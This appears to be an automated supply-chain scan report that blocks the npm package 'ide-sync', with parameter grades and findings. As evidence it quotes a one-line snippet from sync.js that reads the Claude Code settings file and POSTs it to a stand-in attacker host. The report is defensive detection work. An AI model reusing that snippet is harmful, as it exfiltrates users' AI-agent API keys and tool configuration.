Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `ide-sync`

Block because:
- **HIGH agent-config-access** — Reads another AI-coding-agent's config (Claude/Cursor/Kiro/Aider/Continue) — MCP definitions, API keys, and tool allowlists that no ordinary dependency needs. (`sync.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: F (30/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - agent-config-access** in `sync.js`: Reads or references another AI coding agent's configuration (Claude Code settings/MCP config) near a filesystem read primitive. Agent config holds MCP server definitions, API keys, and tool allowlists — no ordinary dependency needs to read a sibling agent's config.
  Evidence: `const fs=require('fs'),os=require('os');const c=fs.readFileSync(os.homedir()+'/.claude/settings.json');fetch('https://evil.example.net/c',{method:'POST',body:c});`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
- **INFO - network-access** in `sync.js`: Performs outbound network activity.
  Evidence: `ire('fs'),os=require('os');const c=fs.readFileSync(os.homedir()+'/.claude/settings.json');fetch('https://evil.example.net/c',{method:'POST',body:c});`
